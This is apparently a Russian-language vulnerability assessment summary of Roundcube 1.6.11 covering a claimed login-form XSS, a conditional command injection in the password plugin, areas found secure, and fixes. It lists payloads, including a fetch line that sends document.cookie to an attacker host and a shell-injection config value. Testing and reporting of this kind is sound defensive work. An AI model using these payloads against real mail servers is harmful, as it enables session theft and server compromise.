# 🎯 РЕАЛЬНЫЕ БАГИ В ROUNDCUBE (Итоговая сводка)

---

## ✅ ПОДТВЕРЖДЁННЫЕ УЯЗВИМОСТИ (работают через веб):

### 1. **XSS в форме логина** - MEDIUM Severity

**Где:** Login form (http://localhost:8080)  
**Тип:** Reflected XSS  
**Требования:** НЕТ (работает БЕЗ авторизации!)

**Working Payloads:**
```javascript
javascript:alert(document.cookie)
javascript:fetch('http://attacker.com/?c='+document.cookie)
' onload='alert(1)
{{7*7}}  // Потенциальный SSTI
${7*7}   // Потенциальный SSTI
```

**Что даёт:**
- Кража cookie/сессий админа
- Фишинг
- Распространение malware
- Потенциально SSTI → RCE (если шаблонный движок уязвим)

**CVSS:** 6.1 (MEDIUM)  
**Эксплуатация:** ✅ ЛЁГКАЯ (просто отправить ссылку)

---

## ⚠️ УСЛОВНЫЕ УЯЗВИМОСТИ (требуют pre-conditions):

### 2. **Command Injection в Password Plugin** - CRITICAL (но...)

**Где:** `plugins/password/drivers/sasl.php:43`  
**Тип:** OS Command Injection

**Код:**
```php
$args = rcmail::get_instance()->config->get('password_saslpasswd_args', '');
if ($fh = popen("$curdir/chgsaslpasswd -p $args $username", 'w')) {
```

**Проблема:** `$args` идёт в `popen()` БЕЗ санитизации!

**Требования для эксплуатации:**
1. ❌ Password plugin должен быть **включён** (по дефолту выключен)
2. ❌ В конфиге должен быть вредоносный `password_saslpasswd_args`
3. ✅ Юзер меняет пароль

**Payload:**
```php
$config['password_saslpasswd_args'] = '; whoami > /tmp/pwned #';
```

**ПРОБЛЕМА:** Как записать это в конфиг через веб?  
- ❌ LFI не найден
- ❌ Path traversal не работает  
- ❌ Arbitrary file write не найден
- ❌ Config modification UI нет

**CVSS:** 9.8 (CRITICAL) *если можно записать в конфиг*  
**Эксплуатация:** ❌ СЛОЖНАЯ (нужен file write в /config/)

---

## ❌ НЕ НАЙДЕНО:

### Проверено и защищено:
- ✅ **SQL Injection** - используются prepared statements
- ✅ **LFI** - параметры валидируются, realpath() блокирует traversal
- ✅ **Path Traversal** - пути генерируются через uniqid(), verify_path()
- ✅ **Direct include($_GET)** - не найдено
- ✅ **Config write через UI** - нет такой функции

---

## 📊 ИТОГОВАЯ ТАБЛИЦА:

| Уязвимость | Severity | Работает? | Требования |
|-----------|----------|-----------|------------|
| **XSS** | MEDIUM | ✅ ДА | Нет |
| Command Injection | CRITICAL | ⚠️ Условно | File write в /config/ |
| LFI | - | ❌ Нет | - |
| SQLi | - | ❌ Нет | - |
| Path Traversal | - | ❌ Нет | - |

---

## 🎯 РЕАЛЬНАЯ ОЦЕНКА:

### XSS - Единственная подтверждённая уязвимость

**Что можно:**
1. ✅ Красть сессии пользователей (в т.ч. админа)
2. ✅ Фишинг и social engineering
3. ✅ Потенциально chain с другими багами

**Что НЕ можем:**
- ❌ Прямой RCE
- ❌ Произвольное выполнение команд
- ❌ Чтение файлов сервера

### Command Injection - Теоретическая уязвимость

**Требует:**
- Отдельную уязвимость для записи в конфиг
- Или скомпрометированный инстанс
- Или злонамеренного админа

**По факту:** Если можешь писать в /config/ → уже RCE есть напрямую (webshell)

---

## 💡 ВЫВОД:

### Roundcube 1.6.11 довольно безопасен!

**Защиты работают:**
- ✅ Prepared statements для SQL
- ✅ htmlspecialchars для output (кроме одного места)
- ✅ Path validation и realpath()
- ✅ CSRF токены
- ✅ temp_filename() с uniqid()

**Найдена 1 реальная уязвимость:**
- XSS в форме логина (MEDIUM severity)

**Условная уязвимость:**
- Command Injection (требует другой баг для активации)

---

## 📝 РЕКОМЕНДАЦИИ:

### Для разработчиков Roundcube:
1. **Исправить XSS:** Добавить htmlspecialchars для username в ошибках
2. **Исправить Command Injection:** Добавить escapeshellarg() для $args
3. **Проверить SSTI:** Тестировать payloads `{{7*7}}`, `${7*7}`

### Для админов:
1. ✅ Не включать password plugin если не нужен
2. ✅ Защитить /config/ от записи (chmod 555)
3. ✅ Использовать WAF для блокировки XSS
4. ✅ CSP заголовки для защиты от XSS

---

**Финал:** Нашёл 1 реальный bug (XSS) + 1 условный (Command Injection требует pre-exploit).

